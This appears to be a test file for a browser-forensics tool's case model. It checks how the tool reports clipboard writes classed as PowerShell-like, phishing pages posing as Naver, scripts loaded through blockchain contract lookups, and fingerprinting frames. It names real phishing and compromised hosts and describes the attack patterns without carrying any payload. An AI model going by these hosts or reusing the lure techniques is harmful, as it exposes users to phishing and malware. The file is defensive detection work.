  const many = obs(Array.from({ length: 60 }, (_, k) => ev(15000 + k * 85, { method: 'POST', url: 'https://books.example/api/2025-01/graphql.json', has_post_data: true, post_data: JSON.stringify({ query: 'query badgeByHandle($h: String!) { badge(handle: $h) { id } }', variables: { h: handle(k), n: k } }) })));
  assert.ok(!many.some((o) => o.id === 'session-polling'), 'different requests are not polling: ' + JSON.stringify(many.filter((o) => /polled/.test(o.title)).map((o) => o.title)));
  const diff = many.find((o) => o.id === 'requests-asking-different-things'); assert.ok(diff && diff.weight === 'info' && /^60 requests to \/api\/2025-01\/graphql\.json on books\.example, asking for \d+ different things$/.test(diff.title) && /digit/.test(diff.detail), JSON.stringify(diff));
  // a status poll with a timestamp and a random id in each request is still polling
  const poll = obs(Array.from({ length: 40 }, (_, k) => ev(1000 + k * 1000, { method: 'GET', url: 'https://kit.example/status?id=a7f3c9&t=' + (1765627200000 + k * 1000) + '&r=' + (k * 7919 + 104729).toString(36) + 'q' + k })));
  assert.ok(poll.some((o) => o.id === 'session-polling' && o.weight === 'notable'), 'a poll with changing timestamps stays polling: ' + JSON.stringify(poll.map((o) => o.id)));
  const same = obs(Array.from({ length: 35 }, (_, k) => ev(1000 + k * 2000, { method: 'POST', url: 'https://login.kit.example/token', has_post_data: true, post_data: 'grant_type=device_code&device_code=QWERTY-ABCDEF' })));
  assert.ok(same.some((o) => o.id === 'session-polling'), 'the same body every 2 s is polling'); }
console.log('case-model many different requests to one address are not polling ok');
// A text field the page removed right after it wrote to the clipboard is said in the clipboard finding (ragimedical.com.br removed a textarea 0.4 s after the write).
{ const t0 = Date.UTC(2026, 11, 13, 7, 13, 0); let n = 0; const ev = (ms, type, extra) => Object.assign({ event_id: 'CR' + (++n), type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://clinic.example/' }, extra);
  const evs = [{ event_id: 'CR0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, ev(100, 'did-navigate', { url: 'https://clinic.example/', http_response_code: 200 }), ev(33790, 'pointerdown', { is_trusted: true, target: { selector: 'div.cjs-container' } }),
    ev(33800, 'clipboard-write-attempt', { operation: 'write', phase: 'attempt', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch'], content_length: 101, content_hash: 'cd'.repeat(32), plaintext_retained: false }),
    ev(34200, 'dom-mutation-summary', { added_nodes: 0, removed_nodes: 2, removed_elements: [{ tag: 'textarea' }, { tag: 'header', text_chars: 90, children: 2 }] })];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CR' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es)).find((x) => x.id === 'clipboard-command-like');
  assert.ok(o && /0\.4 s after the write, the page removed a textarea element from itself \(described without its text\)\./.test(o.detail), JSON.stringify(o && o.detail)); }
console.log('case-model a text field removed after a clipboard write ok');

// Where an observation stands in the list. The viewer's Overview listed observations of the same weight in the order they
// happened, so a retailer's case opened with "14 credential-like value(s) persisted in browser storage" and "cookies with attributes worth
// a look", with "Text typed ... was sent to ingest.quantummetric.com while it was being typed" further down. Observations that a pattern
// name is given for (the names shown in the header) now come first within their weight, in the order of the table of names; the rest
// follow in the order they happened.
{ const o = [{ id: 'token-persisted', weight: 'notable', ms: 1000 }, { id: 'cookie-hygiene', weight: 'notable', ms: 2000 }, { id: 'typed-text-sent-while-typing', weight: 'notable', ms: 9000 }, { id: 'fingerprinting-probes', weight: 'notable', ms: 3000 }, { id: 'clipboard-command-like', weight: 'high', ms: 9500 }, { id: 'page-content-sent', weight: 'notable', ms: 8000 }, { id: 'session-cookies-in-jar', weight: 'info', ms: 500 }];
  assert.equal(typeof model.observationRank, 'function'); assert.ok(model.observationRank(o[2]) < model.observationRank(o[0]) && model.observationRank(o[0]) === model.observationRank(o[1]), 'a named pattern ranks before an unnamed one; unnamed ones rank alike');
  const sorted = model.orderObservations(o).map((x) => x.id);
  assert.equal(sorted[0], 'clipboard-command-like', 'high attention first'); assert.deepEqual(sorted.slice(-3), ['token-persisted', 'cookie-hygiene', 'session-cookies-in-jar'], 'unnamed ones in the order they happened, information last: ' + sorted.join(','));
  assert.ok(sorted.indexOf('typed-text-sent-while-typing') < sorted.indexOf('token-persisted') && sorted.indexOf('page-content-sent') < sorted.indexOf('cookie-hygiene') && sorted.indexOf('fingerprinting-probes') < sorted.indexOf('token-persisted'), sorted.join(','));
  assert.deepEqual(model.orderObservations(o).length, o.length); assert.deepEqual(o.map((x) => x.id)[0], 'token-persisted', 'the list given is not changed');
}
console.log('case-model observations a pattern is named for come first ok');

// A brand whose pages are not in English, and the brand's own site shown in a frame. A page on a free-hosting name
// (11 Dec 2026) titled "비밀번호 재확인 : 네이버ID" asked for a Naver password again. It first showed Naver's own e-document site
// in a frame, dimmed, under its own "re-confirm your password" line. The case said nothing about a brand: Naver was not in the table,
// and a title counted as a sign-in title only in English. Naver is added, sign-in words in several languages count, and when the
// brand's own site was loaded in a frame of such a page the observation says so.
{ const t0 = Date.UTC(2026, 11, 11, 3, 16, 56); const ev = (n, type, extra) => Object.assign({ event_id: 'NV' + n, type: type, timestamp_utc: new Date(t0 + n * 400).toISOString(), tab_id: 'T', window_id: 'W' }, extra || {});
  const lure = 'https://navemalogin.kesug.com/?i=1&loading_done=1'; const run = (title, withFrame, url) => { const u = url || lure; const list = [ev(1, 'tab-created', { url: u }), ev(2, 'did-navigate', { url: u, http_response_code: 200 }), ev(3, 'page-title', { title: '네이버 전자문서' })].concat(withFrame ? [ev(4, 'network-request', { source_id: 'cdp.network', request_id: 'F1', url: 'https://invoice.naver.com/main', method: 'GET', resource_type: 'Document', initiator: { type: 'parser' } })] : [], [ev(5, 'page-title', { title: title })]);
    list.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const m = model.buildCaseModel({ manifest: { case_id: 'NV' }, events: list, artifacts: [] }); const es = m.events || list; return model.deriveObservations(m, es, model.extractIndicators(m, es)); };
  const o = run('비밀번호 재확인 : 네이버ID', true); const f = o.find((x) => x.id === 'brand-impersonation-host');
  assert.ok(f && f.weight === 'notable' && f.title === 'Page presents as Naver but is served from navemalogin.kesug.com', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.match(f.detail, /The page also loaded Naver\u2019s own site \(invoice\.naver\.com\) in a frame: what is shown around or under the page\u2019s own fields can be the genuine site\./, f.detail);
  assert.ok(model.behaviourTags(o).some((t) => t.label === 'brand sign-in on another host'), JSON.stringify(model.behaviourTags(o).map((t) => t.label)));
  const plain = run('비밀번호 재확인 : 네이버ID', false).find((x) => x.id === 'brand-impersonation-host'); assert.ok(plain && !/in a frame/.test(plain.detail), 'no frame, no sentence about one');
  // the genuine site is not told, and a page that only names the brand with no sign-in words is not told
  assert.ok(!run('비밀번호 재확인 : 네이버ID', false, 'https://nid.naver.com/user2/help/pwInquiry').some((x) => x.id === 'brand-impersonation-host'), 'Naver\u2019s own host');
  assert.ok(!run('네이버 뉴스 모음', false, 'https://blog.example.invalid/k-news').some((x) => x.id === 'brand-impersonation-host'), 'a page about the brand, with no sign-in words in its title or address');
  // sign-in words in other languages count for a brand already known
  const es = run('Iniciar sesi\u00f3n en PayPal', false, 'https://pagos-seguro.example.invalid/acceso'); assert.ok(es.some((x) => x.id === 'brand-impersonation-host' && /PayPal/.test(x.title)), JSON.stringify(es.map((x) => [x.id, x.title])));
  assert.ok(model.brandForHost('invoice.naver.com') && model.brandForHost('ssl.pstatic.net') && model.brandForHost('navemalogin.kesug.com') === null);
}
console.log('case-model a brand in another language and its own site in a frame ok');

// Cloudflare's own check frame is not told as the site's doing. A page protected by Cloudflare's check loads a frame from
// challenges.cloudflare.com; that frame reads browser properties and talks to the page around it. In 198 saved cases of real sites, 20
// carried "notable: Browser fingerprinting probes by https://challenges.cloudflare.com" and 22 "notable: postMessage received from parent
// ... into https://challenges.cloudflare.com" (job, course, lyrics and shop sites), and the name "fingerprinting probes" stood in the header
// of cases that never got past the check. Both are now information and say whose frame it is. The same from any other origin is unchanged.
{ const t0 = Date.UTC(2026, 11, 11, 3, 15, 50); const CF = 'https://challenges.cloudflare.com'; const hook = (ms, origin, frame, name, data) => ({ event_id: 'CFN' + ms, type: 'main-world-hook-event', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', origin: origin, frame: frame, page_url: 'https://shop.example/', hook_event_name: name, hook_data: data });
  const fp = { families: [{ family: 'canvas', count: 1, details: [] }, { family: 'webgl', count: 2, details: ['UNMASKED_RENDERER'] }, { family: 'audio', count: 1, details: [] }, { family: 'navigator', count: 5, details: [] }], family_count: 4, strong_families: 3, likely_fingerprinting: true };
  const msg = (ms, into, from, rel) => hook(ms, into, into === 'https://shop.example' ? 'top' : 'subframe', 'cross-context-message', { capability: 'messaging', via: 'window.postMessage', direction: 'received', origin: from, source_relation: rel, data_type: 'object', ports: 0, classification: 'contains-url', cross_origin: true, count: 1, bytes: 140, sample: '{"event":"init","url":"https://shop.example/"}' });
  const run = (list) => { const evs = [{ event_id: 'CFN0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CFN' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const o = run([hook(500, CF, 'subframe', 'fingerprint-probe-summary', fp), msg(600, CF, 'https://shop.example', 'parent'), msg(700, CF, 'https://shop.example', 'parent')]);
  const f = o.find((x) => x.id === 'fingerprinting-probes'); assert.ok(f && f.weight === 'info' && f.title === 'Browser properties read by Cloudflare\u2019s check frame (challenges.cloudflare.com) (4 families)', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.match(f.detail, /^A page protected by Cloudflare\u2019s check loads this frame; the reads are the frame\u2019s, not the page\u2019s\. canvas/);
  const m = o.find((x) => /^cross-context-message/.test(x.id)); assert.ok(m && m.weight === 'info' && m.title === 'postMessage received from parent https://shop.example \u00b7 2 message(s)', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.match(m.detail, /^Cross-origin message into https:\/\/challenges\.cloudflare\.com, the frame of Cloudflare\u2019s check: the page and that frame exchange messages while the check runs\. Content classified as contains-url\./);
  assert.equal(model.verdictOf(o).level, 'clear'); assert.ok(!model.behaviourTags(o).some((t) => t.label === 'fingerprinting probes'));
  // unchanged: the same probes and the same message with another origin
  const other = run([hook(500, 'https://tracker.other.example', 'subframe', 'fingerprint-probe-summary', fp), msg(600, 'https://widget.other.example', 'https://shop.example', 'parent')]);
  assert.ok(other.some((x) => x.id === 'fingerprinting-probes' && x.weight === 'notable' && x.title === 'Browser fingerprinting probes by https://tracker.other.example (4 families)'), JSON.stringify(other.map((x) => [x.id, x.weight, x.title])));
  assert.ok(other.some((x) => x.id === 'cross-context-message' && x.weight === 'info'), 'a message that holds only an address is information from any origin');
  // a lookalike host is not Cloudflare's frame
  const fake = run([hook(500, 'https://challenges.cloudflare.com.check.example', 'subframe', 'fingerprint-probe-summary', fp)]); assert.ok(fake.some((x) => x.id === 'fingerprinting-probes' && x.weight === 'notable'));
}
console.log('case-model Cloudflare\'s check frame is told as its own ok');

// The same for the other bot checks whose frames a page loads: DataDome (captcha-delivery.com), hCaptcha, reCAPTCHA's own
// host, Arkose Labs and HUMAN. A review site's case (11 Dec 2026) had four notable lines from geo.captcha-delivery.com alone: probes,
// messages and two WebAssembly lines.
{ const t0 = Date.UTC(2026, 11, 11, 5, 17, 57); const DD = 'https://geo.captcha-delivery.com'; const hook = (ms, origin, frame, name, data) => ({ event_id: 'DDN' + ms, type: 'main-world-hook-event', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', origin: origin, frame: frame, page_url: 'https://reviews.example/', hook_event_name: name, hook_data: data });
  const fp = { families: [{ family: 'canvas', count: 1, details: [] }, { family: 'webgl', count: 2, details: [] }, { family: 'audio', count: 1, details: [] }, { family: 'navigator', count: 5, details: [] }], family_count: 4, strong_families: 3, likely_fingerprinting: true };
  const evs = [{ event_id: 'DDN0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, hook(500, DD, 'subframe', 'fingerprint-probe-summary', fp), hook(600, DD, 'subframe', 'wasm-load', { how: 'new Module', byte_length: 2048, magic_ok: true }),
    hook(700, 'https://reviews.example', 'top', 'cross-context-message', { capability: 'messaging', via: 'window.postMessage', direction: 'received', origin: DD, source_relation: 'child-frame', data_type: 'string', ports: 0, classification: 'contains-url', cross_origin: true, count: 1, bytes: 90, sample: '{"eventType":"load","url":"https://geo.captcha-delivery.com/c"}' })];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'DDN' }, events: evs, artifacts: [] }); const es = mm.events || evs; const o = model.deriveObservations(mm, es, model.extractIndicators(mm, es));
  assert.ok(o.every((x) => x.weight === 'info'), 'nothing from the check\'s frame is notable: ' + JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.ok(o.some((x) => x.title === 'Browser properties read by DataDome\u2019s check frame (geo.captcha-delivery.com) (4 families)'), JSON.stringify(o.map((x) => x.title)));
  assert.ok(o.some((x) => x.id === 'wasm-module-loaded' && x.title === 'WebAssembly module new Module (2.0 KiB) by DataDome\u2019s check frame (geo.captcha-delivery.com)'), JSON.stringify(o.map((x) => x.title)));
  assert.ok(o.some((x) => x.id === 'cross-context-message' && /from the frame of DataDome\u2019s check/.test(x.detail)), JSON.stringify(o.map((x) => [x.id, x.detail.slice(0, 120)])));
  assert.equal(model.checkFrameOf('https://newassets.hcaptcha.com'), 'hCaptcha'); assert.equal(model.checkFrameOf('https://www.recaptcha.net'), 'reCAPTCHA'); assert.equal(model.checkFrameOf('https://client-api.arkoselabs.com'), 'Arkose Labs'); assert.equal(model.checkFrameOf('https://challenges.cloudflare.com'), 'Cloudflare');
  assert.equal(model.checkFrameOf('https://www.google.com'), '', 'a host that serves much else is not taken as a check frame'); assert.equal(model.checkFrameOf('https://captcha-delivery.com.evil.example'), ''); assert.equal(model.checkFrameOf('http://challenges.cloudflare.com'), '', 'only over https');
}
console.log('case-model the frames of other bot checks are told as their own ok');

// What became of the request to the address a contract returned. A compromised blog (11 Dec 2026) read a contract that
// returned https://workbrfr.com; the page then asked that host for a script and the name did not resolve. The case said "1 request to
// it followed, 1 of them for a script or a document" and stopped there, as if the next stage had loaded; that it had not was only in a
// separate line about a script that never arrived. The observation now says how the requests ended: answered (with the status), not
// answered (with the browser's error), or still unanswered when the recording ended.
{ const abi = (buf) => { const len = buf.length.toString(16).padStart(64, '0'); const data = buf.toString('hex').padEnd(Math.ceil(buf.length / 32) * 64, '0'); return '0x' + '20'.padStart(64, '0') + len + data; }; const rpc = (hex) => JSON.stringify({ jsonrpc: '2.0', id: 1, result: hex });
  const fact = model.contractResultFacts(rpc(abi(Buffer.from('https://workbrfr.example'))))[0]; assert.equal(fact.kind, 'address');
  const t0 = Date.UTC(2026, 11, 11, 6, 12, 6); const iso = (ms) => new Date(t0 + ms).toISOString(); const u = 'https://blog.example/post';
  const call = (id, ms) => ({ event_id: id, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.network', request_id: id, method: 'POST', url: 'https://rpc.node.test/', has_post_data: true, post_data: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_call', params: [{ to: '0x' + '0d'.repeat(20), data: '0xb68d1809' }, 'latest'] }) });
  const res = (id, ms) => Object.assign({ event_id: id + '-res', type: 'contract-read-result', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, request_id: id, url: 'https://rpc.node.test/', rpc_host: 'rpc.node.test', derived: true }, fact);
  const get = (id, ms) => ({ event_id: id, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.network', request_id: id, method: 'GET', url: 'https://workbrfr.example/api.php?s=8f13', resource_type: 'Script' });
  const end = (type, id, ms, extra) => Object.assign({ event_id: id + '-' + type, type: type, timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.network', request_id: id }, extra);
  const obs = (tail) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }, call('q1', 1000), res('q1', 1100), get('g1', 1400)].concat(tail); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CA' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).find((x) => x.id === 'contract-read-returned-address'); };
  const dead = obs([end('network-failed', 'g1', 1500, { error_text: 'net::ERR_NAME_NOT_RESOLVED', canceled: false, resource_type: 'Script' })]);
  assert.ok(dead && dead.weight === 'high', JSON.stringify(dead)); assert.match(dead.detail, /workbrfr\.example: 1 request to it followed, 1 of them for a script or a document; it was not answered: net::ERR_NAME_NOT_RESOLVED \(no address was found for that name\)\. /, dead.detail);
  const live = obs([end('network-response', 'g1', 1600, { status: 200, url: 'https://workbrfr.example/api.php?s=8f13', mime_type: 'application/javascript' })]); assert.match(live.detail, /workbrfr\.example: 1 request to it followed, 1 of them for a script or a document; answered with HTTP 200\. /, live.detail);
  const open = obs([end('network-open-at-finish', 'g1', 20000, { url: 'https://workbrfr.example/api.php?s=8f13', resource_type: 'Script', response_started: false, bytes_received: 0 })]); assert.match(open.detail, /workbrfr\.example: 1 request to it followed, 1 of them for a script or a document; no answer had come when the recording ended\. /, open.detail);
  const none = obs([]); assert.match(none.detail, /workbrfr\.example: 1 request to it followed, 1 of them for a script or a document\. /, 'with no ending journaled the sentence is as before: ' + none.detail);
}
console.log('case-model what became of the request to a contract\'s address ok');

// An address whose whole path is a long run of letters. The same compromised blog loaded a second outside script (served
// with comments in Russian: "request encoding function", "random case"). It names the cookie string, local storage, the time zone, the
// screen size and navigator.webdriver, has a function that writes text through a table as pairs of letters, and asks its own host for
// such a path: GET https://<host>/maokKmodRjVbnXTU... (120 letters, no digits, no file name, no query). The case said nothing of it.
// Counted first: in 404 saved cases of real sites this is the only request to another site with such a path. It is told as what it is:
// an address of a shape a script makes to carry data in a code of its own; what it holds is not known from the recording.
{ const t0 = Date.UTC(2026, 11, 11, 6, 12, 6); const iso = (ms) => new Date(t0 + ms).toISOString(); const u = 'https://blog.example/post'; const run120 = 'maokKmodRjVbnXTUOKRaEgfnrAMASMHgrjrJrAvBNPeBdsbEvBJRbEYqvBnPkfozozOzozoZOzoznpyqZxOZNPNPbeNPfbaQkLmNoPqRsTuVwXyZabCDefGHijKLmn';
  const req = (id, ms, url, extra) => Object.assign({ event_id: id, type: 'network-request', timestamp_utc: iso(ms), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.network', request_id: id, method: 'GET', url: url, resource_type: 'Fetch', initiator: { type: 'script', url: 'https://tds.other.example/XC.js' } }, extra || {});
  const obs = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'N', type: 'did-navigate', timestamp_utc: iso(100), tab_id: 'TAB-1', url: u }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'LP' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const o = obs([req('r1', 18600, 'https://tds.other.example/' + run120), { event_id: 'r1-resp', type: 'network-response', timestamp_utc: iso(19400), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.network', request_id: 'r1', status: 500, url: 'https://tds.other.example/' + run120 }]);
  const f = o.find((x) => x.id === 'letters-only-path-sent'); assert.ok(f && f.weight === 'notable' && f.title === 'A request to tds.other.example has a path that is one run of ' + run120.length + ' letters', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.equal(f.detail, 'GET https://tds.other.example/maokKmodRjVbnXTUOKRaEgfn\u2026 (' + run120.length + ' letters in upper and lower case, no digits, no file name, no query), asked by a script from https://tds.other.example/XC.js on a page of blog.example, a different site; answered with HTTP 500. An address that a person follows or a site\u2019s pages use has words, digits or a file name; a run like this is the shape a script gives data it writes in a code of its own. What it holds is not known from the recording.');
  assert.ok(model.behaviourTags(o).some((t) => t.label === 'data-shaped address asked of another site'), JSON.stringify(model.behaviourTags(o).map((t) => t.label)));
  // not this: the page's own site, a path with digits or a file name, a query, a short run, words in several parts
  const no = (url, why) => assert.ok(!obs([req('r1', 18600, url)]).some((x) => x.id === 'letters-only-path-sent'), why);
  no('https://blog.example/' + run120, 'the page\u2019s own site'); no('https://cdn.other.example/assets/' + run120.slice(0, 40) + '7f3a' + run120.slice(40) + '.js', 'digits and a file name'); no('https://tds.other.example/' + run120 + '?v=1', 'a query'); no('https://tds.other.example/' + run120.slice(0, 40), 'forty letters'); no('https://docs.other.example/guides/getting/started/with/' + run120.slice(0, 50), 'a deep path');
}
console.log('case-model an address that is one run of letters ok');
// Page code that looks a host up on a blockchain and can add a script, read at capture (chain-lookup-code-served). The case
// says whether any request to the code's RPC host was seen, and says nothing of why.
{ const t0 = Date.UTC(2026, 11, 11, 9, 12, 52); const iso = (ms) => new Date(t0 + ms).toISOString(); const u = 'https://setup.example/';
  const served = { event_id: 'C1', type: 'chain-lookup-code-served', timestamp_utc: iso(900), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.network', url: u, is_page: true, where: 'inline script 2', rpc_hosts: ['rpc.chain.example'], rpc_urls: ['https://rpc.chain.example/v1'], names: ['demo-lookup.eth'], contracts: ['0x00000000000000000000000000000000000c0ffe'], attributes: { 'data-record': 'next-domain', 'data-manual': 'true' }, signals: ['a contract call', 'a script element made', 'a name-record text read'], artifact_id: 'A4', derived: true };
  const obs = (list) => { const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'N', type: 'did-navigate', timestamp_utc: iso(100), tab_id: 'TAB-1', url: u }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CL' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const o = obs([served]); const f = o.find((x) => x.id === 'chain-lookup-code');
  assert.ok(f && f.weight === 'notable' && f.title === 'Code of the page on setup.example looks up the blockchain name demo-lookup.eth and can add a script to the page', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.ok(/not run/.test(f.detail) && /rpc\.chain\.example/.test(f.detail) && /data-record="next-domain"/.test(f.detail) && /No request to rpc\.chain\.example was seen while recording/.test(f.detail) && !/because|clicked|would/.test(f.detail), f.detail);
  const asked = { event_id: 'R1', type: 'network-request', timestamp_utc: iso(4200), tab_id: 'TAB-1', page_url: u, source_id: 'cdp.network', request_id: 'R1', method: 'POST', url: 'https://rpc.chain.example/v1', resource_type: 'Fetch' };
  const g = obs([served, asked]).find((x) => x.id === 'chain-lookup-code'); assert.ok(g && /A request to rpc\.chain\.example was seen 3\.3 s later/.test(g.detail), g && g.detail);
}
console.log('case-model page code that looks a host up on a blockchain ok');
// Contentsquare's recording upload (153 KB compressed, 1.2 MB of JSON) holds the page as a node list with
// names, attributes and text, and the case named it only "Data whose values are page element names". Its format is named now, as FullStory's,
// Datadog's and LogRocket's are; a list of events of the same shape without a page tree or the tag's version is not named.
{ const t0 = Date.UTC(2026, 11, 14, 4, 0, 0); let n = 0; const ev = (ms, extra) => ({ event_id: 'CQ' + (++n), type: 'network-request', timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://store.example/', method: 'POST', resource_type: 'XHR', has_post_data: true, request_id: 'R' + n, ...extra });
  const tree = { 1: { type: 9, baseURI: 'https://store.example/', activeId: 2 }, 2: { type: 1, localName: 'input', attributes: { id: 'q', placeholder: 'Search' }, state: { value: '' } }, 3: { type: 1, localName: 'div', attributes: { class: 'hero' } }, 4: { type: 3, data: 'Spring sale' } }; for (let k = 5; k < 60; k++) tree[k] = { type: 1, localName: k % 2 ? 'li' : 'span', attributes: { class: 'item-' + k }, nextSibling: k + 1 };
  const body = JSON.stringify([{ date: 1797196494277, type: 72, args: ['tag-version', '15.289.0'] }, { date: 1797196494281, type: 102, args: [tree] }]);
  const plain = JSON.stringify(Array.from({ length: 60 }, (_, k) => ({ date: 1797196494300 + k, type: 19, args: ['https://store.example/images/product-' + k + '.jpg'] })));
  const obs = (list) => { const evs = [{ event_id: 'CQ0', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CQ' }, events: evs, artifacts: [] }); return model.deriveObservations(mm, mm.events || evs); };
  assert.ok(body.length >= 2048 && plain.length >= 2048, 'bodies are past the 2 KB floor'); const o = obs([ev(1000, { url: 'https://k-us1.recorder.example/v2/recording?rt=7', post_data: body })]).find((x) => /recorder\.example in a request body/.test(x.title));
  assert.ok(o && o.title === 'A session-recording upload in Contentsquare\u2019s format sent to k-us1.recorder.example in a request body', JSON.stringify(o && [o.weight, o.title]));
  assert.ok(/Contentsquare\u2019s recording format/.test(o.detail) && /this upload holds the page as a list of its elements/.test(o.detail), o.detail);
  const q = obs([ev(1000, { url: 'https://k-us1.recorder.example/v2/recording?rt=7', post_data: plain })]).find((x) => /Contentsquare/.test(x.title));
  assert.ok(!q, 'the same shape without a page tree or the tag version is not named: ' + (q && q.title)); }
console.log('case-model Contentsquare recording format is named ok');
// A cookie another site set inside a page stays third-party when the tab later ends on that site. Judged by the tabs’ final addresses alone, a tab that ends on
// the second origin makes the cookie that origin set from a frame first-party; the browser reports the top-level site with each Set-Cookie.
{ const t0 = Date.parse('2026-12-14T02:42:45Z'); const at = (ms) => new Date(t0 + ms).toISOString();
  const mk = (endUrl, key) => { const ev = [{ event_id: 'P0', type: 'session-start', timestamp_utc: at(0) }, { event_id: 'P1', type: 'tab-created', timestamp_utc: at(10), tab_id: 'TAB-p', url: 'https://shop.first-example.test/' },
    { event_id: 'P2', type: 'did-navigate', timestamp_utc: at(100), tab_id: 'TAB-p', url: 'https://shop.first-example.test/', http_response_code: 200 },
    { event_id: 'P3', type: 'network-request', timestamp_utc: at(200), tab_id: 'TAB-p', request_id: 'RQ1', url: 'https://t.second-example.test/api/data', method: 'GET', page_url: 'https://shop.first-example.test/' },
    Object.assign({ event_id: 'P4', type: 'network-response-cookies', timestamp_utc: at(210), tab_id: 'TAB-p', request_id: 'RQ1', page_url: 'https://shop.first-example.test/', set_cookie_lines: ['tp_id=abc123; Path=/; Max-Age=86400'], blocked: [] }, key ? { cookie_partition_key: key } : {}),
    { event_id: 'P5', type: 'did-navigate', timestamp_utc: at(900), tab_id: 'TAB-p', url: endUrl, http_response_code: 200 }, { event_id: 'P6', type: 'session-end', timestamp_utc: at(1200) }];
    const m = model.buildCaseModel({ manifest: { case_id: 'CASE-P' }, events: ev, artifacts: [] }); return model.extractIndicators(m, ev).cookies.find((c) => c.name === 'tp_id'); };
  const cross = { hasCrossSiteAncestor: true, topLevelSite: 'https://first-example.test' };
  assert.equal(mk('https://t.second-example.test/after', cross).third_party, true, 'set under another top-level site: third-party though the tab ended on its site');
  assert.equal(mk('https://shop.first-example.test/done', cross).third_party, true, 'and when the tab stays on the first site');
  assert.equal(mk('https://t.second-example.test/after', { hasCrossSiteAncestor: false, topLevelSite: 'https://second-example.test' }).third_party, false, 'set under its own top-level site: first-party');
  assert.equal(mk('https://t.second-example.test/after', null).third_party, false, 'no top-level site recorded: judged by the tabs as before'); }
console.log('case-model a cookie set under another top-level site stays third-party ok');
